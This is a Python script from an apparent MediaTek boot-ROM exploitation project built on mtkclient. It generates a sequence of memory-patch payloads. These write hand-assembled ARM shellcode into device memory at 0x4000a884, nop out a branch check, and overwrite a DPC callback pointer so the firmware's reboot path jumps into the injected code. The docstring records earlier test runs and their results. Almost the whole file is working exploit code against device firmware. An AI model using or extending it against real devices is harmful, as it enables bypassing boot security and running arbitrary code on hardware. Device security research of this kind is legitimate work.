#!/usr/bin/env python3
"""Build the 3ej round list (offline) — key "reboot" + cb = 0x4000a884 with
the MARK shellcode.

3ei proved the DPC block works in the stock "reboot" shape: key = 0x4004c885
"reboot", arg = 0x4004c88c "IMMEDIATE", cb = 0x40035dc0 → the device reset
(MT65xx Preloader on USB).  All the key = 0 runs died.

3ej keeps the working shape and points cb at our code at 0x4000a884 (the
unused "halt" path; words written there by patchcpy29): the 3ed MARK
shellcode (push {r4,lr}; add r0,pc,#0xc; mov r1,#5; bl 0x40009af0;
pop {r4,pc} → 0x4000a808).
  nop, s0..s7 (shellcode @0x4000a884..a8a0), k0 (key "reboot"),
  a0 (arg "IMMEDIATE"), c0 (cb = 0x4000a884 LAST)
A MARK frame after the c0 round's ERR ack = the DPC callback reached our
code (and write_packet works from there).  No MARK = the a884 words still do
not run (then: cb = 0x40000f2c branch B, or move the code).

Run: L1_DA1BOOT=1 L1_DA1BOOT_INFO=1 L1_ROUND3_FILE="$(cat brom_da_test/da1boot/l2run3ej/files.txt)" \
     ./brom_da_test/run_l1.sh 3ej
"""
import os
import subprocess

ROOT = os.environ.get("TAIKO_ROOT", os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
PY = os.path.join(ROOT, "mtkclient/.venv/bin/python")
STUB = os.path.join(ROOT, "brom_da_test/build_l1_stub.py")
OUTDIR = os.path.join(ROOT, "brom_da_test/da1boot/d23stub")
LIST_OUT = os.path.join(ROOT, "brom_da_test/da1boot/l2run3ej/files.txt")

ROUNDS = [
    ("nop.bin", 0x4000A5D8, 0xE320F000),   # nop the bne (as in every run)
    ("s0.bin", 0x4000A884, 0xE92D4010),    # push {r4, lr}
    ("s1.bin", 0x4000A888, 0xE28F000C),    # add r0, pc, #0xc -> 0x4000a89c
    ("s2.bin", 0x4000A88C, 0xE3A01005),    # mov r1, #5
    ("s3.bin", 0x4000A890, 0xEBFFFC96),    # bl 0x40009af0  write_packet
    ("s4.bin", 0x4000A894, 0xE8BD8010),    # pop {r4, pc} -> 0x4000a808
    ("s5.bin", 0x4000A898, 0xE1A00000),    # nop pad
    ("s6.bin", 0x4000A89C, 0x4B52414D),    # "MARK"
    ("s7.bin", 0x4000A8A0, 0x00000000),    # "\0\0\0\0"
    ("k0.bin", 0x400673E8, 0x4004C885),    # dpc key = "reboot"
    ("a0.bin", 0x400673F0, 0x4004C88C),    # dpc arg = "IMMEDIATE"
    ("c0.bin", 0x400673EC, 0x4000A884),    # dpc cb = 0x4000a884 LAST
]


def main():
    os.makedirs(OUTDIR, exist_ok=True)
    for name, dst, word in ROUNDS:
        out = os.path.join(OUTDIR, name)
        r = subprocess.run([PY, STUB, "--mode", "patchcpy29", "--s", "0x1c000",
                            "--dst", hex(dst), "--word", hex(word), "--out", out],
                           cwd=ROOT, capture_output=True, text=True)
        assert r.returncode == 0 and "verify OK" in r.stdout, r.stdout + r.stderr
        print(f"{out}  {hex(dst)} <- {word:08x}")
    new = ["brom_da_test/da1boot/d23stub/" + n for n, _, _ in ROUNDS]
    os.makedirs(os.path.dirname(LIST_OUT), exist_ok=True)
    open(LIST_OUT, "w").write(",".join(new))
    print(f"wrote {LIST_OUT} ({len(new)} rounds: nop, s0..s7, k0, a0, c0)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
